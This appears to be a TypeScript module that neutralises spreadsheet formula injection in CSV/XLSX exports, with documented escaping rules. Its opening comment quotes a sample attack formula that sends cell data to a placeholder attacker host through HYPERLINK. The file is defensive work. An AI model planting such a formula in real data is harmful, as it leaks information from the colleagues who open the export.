/**
 * Spreadsheet formula-injection defence for CSV and XLSX export (CWE-1236).
 *
 * The attack is easy to miss because the injection point and the execution point
 * are different machines. An attacker stores a value like
 *
 *     =HYPERLINK("https://evil.example/?d="&A1,"Click me")
 *
 * in an ordinary text field. Nothing happens here — it is inert text in a
 * database. It executes later, on a colleague's computer, when they export the
 * table and open it in Excel, LibreOffice, or Google Sheets. Our application is
 * the delivery mechanism for an attack against someone else's machine.
 *
 * Pure functions, no I/O, so the escaping rules are unit-tested directly.
 */

/**
 * Characters that make a spreadsheet treat a cell as a formula.
 *
 * `\t` and `\r` are included on purpose: some spreadsheet applications strip
 * leading control characters and then re-evaluate what follows, so `\t=cmd` can
 * become `=cmd` after import. They are listed by OWASP for that reason.
 */
const FORMULA_TRIGGERS = ['=', '+', '-', '@', '\t', '\r'] as const;

/** Prefixed to a dangerous cell. Excel shows the value and does not evaluate it. */
const NEUTRALISER = "'";

/**
 * Is this code point a space character?
 *
 * Written as numeric comparisons rather than a regex character class on purpose.
 * A character class of Unicode space characters is correct but unreviewable:
 * the characters are invisible in a diff, so a reviewer cannot tell whether one
 * was added, removed, or mistyped. Numbers can be checked by eye.
 *
 * Deliberately excludes `\t` (0x09) and `\r` (0x0d). Treating those as generic
 * whitespace here would strip them before they could be tested, making two of
 * the six triggers unreachable while the code still appeared to list them.
 */
function isSpaceCodePoint(cp: number): boolean {
  if (cp === 0x20) return true; // space
  if (cp === 0xa0) return true; // no-break space
  if (cp === 0x1680) return true; // ogham space mark
  if (cp >= 0x2000 && cp <= 0x200a) return true; // en quad .. hair space
  if (cp === 0x202f) return true; // narrow no-break space
  if (cp === 0x205f) return true; // medium mathematical space
  if (cp === 0x3000) return true; // ideographic space
  return false;
}

/** Remove leading space characters, leaving tabs and carriage returns in place. */
function stripLeadingSpaces(value: string): string {
  let i = 0;
  while (i < value.length) {
    const cp = value.codePointAt(i);
    if (cp === undefined || !isSpaceCodePoint(cp)) break;
    i += 1;
  }
  return value.slice(i);
}

/**
 * Would a spreadsheet treat this value as a formula?
 *
 * Leading spaces are stripped first: `"   =cmd"` is dangerous for the same
 * reason `"=cmd"` is, and checking only index 0 of the raw string misses it.
 */
export function isFormulaLike(value: string): boolean {
  const trimmed = stripLeadingSpaces(value);
  if (trimmed.length === 0) return false;
  return FORMULA_TRIGGERS.some((trigger) => trimmed.startsWith(trigger));
}

/**
 * Is this a plain negative number rather than a formula?
 *
 * Without this check, escaping every cell starting with `-` would corrupt every
 * negative figure in every financial export — turning a security control into a
 * data-integrity bug, which is how well-meaning escaping gets removed later.
 */
function isPlainNegativeNumber(value: string): boolean {
  return /^-?\d+(\.\d+)?$/.test(value.trim());
}

/**
 * Neutralise a single cell value.
 *
 * Non-string inputs are returned as their string form untouched: a JavaScript
 * `number` cannot carry a formula, and stringifying it cannot introduce one.
 */
export function escapeCell(value: unknown): string {
  if (value === null || value === undefined) return '';
  if (typeof value !== 'string') return String(value);
  if (isPlainNegativeNumber(value)) return value;
  if (!isFormulaLike(value)) return value;
  return `${NEUTRALISER}${value}`;
}

/** Neutralise every cell in a row. */
export function escapeRow(row: readonly unknown[]): string[] {
  return row.map(escapeCell);
}

/** Neutralise every cell in a table, headers included. */
export function escapeTable(rows: readonly (readonly unknown[])[]): string[][] {
  return rows.map(escapeRow);
}

/**
 * Neutralise the values of a record, leaving keys alone.
 *
 * Keys become column headers and are set by the application, not by users.
 * If that ever stops being true, they need escaping too.
 */
export function escapeRecord(
  record: Readonly<Record<string, unknown>>,
): Record<string, string> {
  const out: Record<string, string> = {};
  for (const [key, value] of Object.entries(record)) {
    out[key] = escapeCell(value);
  }
  return out;
}
